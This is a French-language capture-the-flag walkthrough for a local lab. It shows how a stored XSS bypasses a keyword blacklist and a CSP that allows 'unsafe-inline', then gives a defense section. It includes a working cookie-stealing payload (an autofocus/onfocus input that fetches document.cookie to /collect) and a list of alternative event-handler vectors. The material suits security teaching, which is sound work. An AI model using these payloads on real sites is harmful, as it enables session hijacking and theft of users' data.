# Le Conseil Sous Scellés — XSS Stockée + Contournement de CSP (Difficile)

Challenge cible : **http://localhost:5015/**. Dépose une pétition, transmets-la au Conseil, et
observe ce qui se passe sur `/leaks`.

## Résumé

Ce poste combine deux défenses qui, sur le papier, semblent sérieuses — une liste noire de motifs
interdits, et un en-tête `Content-Security-Policy` — et montre comment chacune peut être
entièrement contournée quand elle est mal conçue. La leçon centrale : **la présence** d'une
protection ne dit rien de son **efficacité réelle**.

## Sous-types

### Filtrage par liste noire (blacklist) — toujours incomplet
Le serveur refuse la publication si le contenu contient `<script`, `onerror`, `onload` ou
`javascript:`. Une liste noire ne peut, par construction, qu'énumérer ce à quoi on a pensé — elle
oublie toujours quelque chose. Ici, elle oublie `onfocus` (et une bonne vingtaine d'autres
gestionnaires d'événements HTML).

### CSP mal configurée (`'unsafe-inline'`)
Une vraie Content-Security-Policy stricte (`script-src 'self'`, sans `'unsafe-inline'`) empêcherait
TOUT script inline de s'exécuter, contournement de filtre ou pas. Mais si `'unsafe-inline'` traîne
dans `script-src` — souvent ajouté "temporairement" pour ne rien casser, puis jamais retiré — la
CSP n'apporte plus aucune protection contre l'injection de script inline. Elle reste utile contre
d'autres choses (chargement de script externe non listé, par exemple), mais pas contre ÇA.

## 1. Comprendre le filtre en l'attaquant frontalement

```bash
curl -s -X POST http://localhost:5015/petition \
  -d "title=Test" -d "content=<script>alert(1)</script>"
```

Réponse : `400 Contenu refusé : motif interdit détecté par le filtre du Conseil.` Essaie aussi
`<img src=x onerror=alert(1)>` et `<svg onload=alert(1)>` — même résultat. Le filtre couvre les
vecteurs les plus connus.

## 2. Vérifier ce que la CSP autorise vraiment

```bash
curl -sI http://localhost:5015/ | grep -i content-security-policy
```

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; object-src 'none'; base-uri 'none'
```

`object-src 'none'` et `base-uri 'none'` ont l'air sérieux — mais `script-src 'self'
'unsafe-inline'` autorise explicitement le JavaScript inline. **Une CSP ne protège que contre ce
qu'elle interdit réellement** : toujours la lire ligne par ligne, jamais se fier à sa seule
présence.

## 3. Trouver un gestionnaire d'événement hors-liste

La liste noire ne connaît que `onerror` et `onload`. HTML en définit des dizaines d'autres. Celui
qui nous intéresse : `onfocus`, combiné à l'attribut `autofocus`, qui force un élément à prendre le
focus **dès le chargement de la page** — sans aucune interaction humaine, exactement ce qu'il faut
pour un bot qui se contente d'ouvrir la page :

```bash
curl -s -X POST http://localhost:5015/petition \
  --data-urlencode "title=Petition legitime" \
  --data-urlencode 'content=<input autofocus onfocus="fetch(`/collect?c=`+document.cookie)">'
```

Cette fois, `201`/`200` : aucun motif de la liste noire n'apparaît dans le payload, et la CSP
(`'unsafe-inline'`) laisse passer l'exécution du gestionnaire `onfocus`.

## 4. Transmettre au Conseil et attendre la relecture

```bash
PID=1   # l'id renvoyé par l'étape précédente
curl -s -X POST http://localhost:5015/submit -d "petition_id=$PID"
```

Le bot "conseiller" (un vrai navigateur headless, avec un cookie de session contenant le flag)
relit périodiquement les pétitions transmises. Quand il ouvre `/petition/<id>`, le champ gagne le
focus automatiquement, `onfocus` se déclenche, et `fetch()` envoie `document.cookie` vers
`/collect` — exactement comme le ferait un vrai utilisateur piégé par un lien, sauf qu'ici
**aucun clic n'est nécessaire**.

## 5. Récupérer le flag

```bash
sleep 5
curl -s http://localhost:5015/leaks
```

## 6. D'autres gestionnaires d'événements "oubliés" classiques

Si `onfocus` avait aussi été bloqué, d'autres vecteurs hors des listes noires habituelles :

```
<select autofocus onfocus=alert(1)><option>1</option></select>
<body onpageshow=alert(1)>
<marquee onstart=alert(1)>texte</marquee>
<video><source onerror=alert(1)>   (si "onerror" seul suffit à filtrer, ceci passe déjà le mot)
<details open ontoggle=alert(1)>
```

C'est précisément pour cette raison qu'une liste noire de motifs est une mauvaise stratégie de
défense à long terme — voir la section Défense.

## Défense

- **Jamais de liste noire pour une sanitization HTML.** Utiliser une liste **blanche** de balises
  et d'attributs autorisés, via une bibliothèque dédiée (`bleach` en Python), qui refuse tout
  attribut `on*` par construction plutôt que d'essayer de les énumérer un par un :

```python
import bleach
content = bleach.clean(content, tags=["b", "i", "p", "br"], attributes={}, strip=True)
```

- **CSP stricte, sans `'unsafe-inline'`** — utiliser un nonce généré côté serveur pour les scripts
  légitimes de la page :

```
Content-Security-Policy: script-src 'self' 'nonce-<valeur-aléatoire-par-requête>'; object-src 'none'; base-uri 'none'
```

  Avec cette CSP, même un `<script>` injecté avec succès ne s'exécuterait pas : il lui manquerait
  le nonce correct, impossible à deviner.
- Auditer sa CSP avec un outil automatisé (ex: [CSP Evaluator de Google](https://csp-evaluator.withgoogle.com/))
  plutôt que de supposer qu'elle est efficace parce qu'elle existe.
- Échapper le HTML par défaut (autoescaping Jinja2) et n'utiliser `| safe` qu'après être passé par
  une sanitization explicite — jamais directement sur une entrée utilisateur brute.
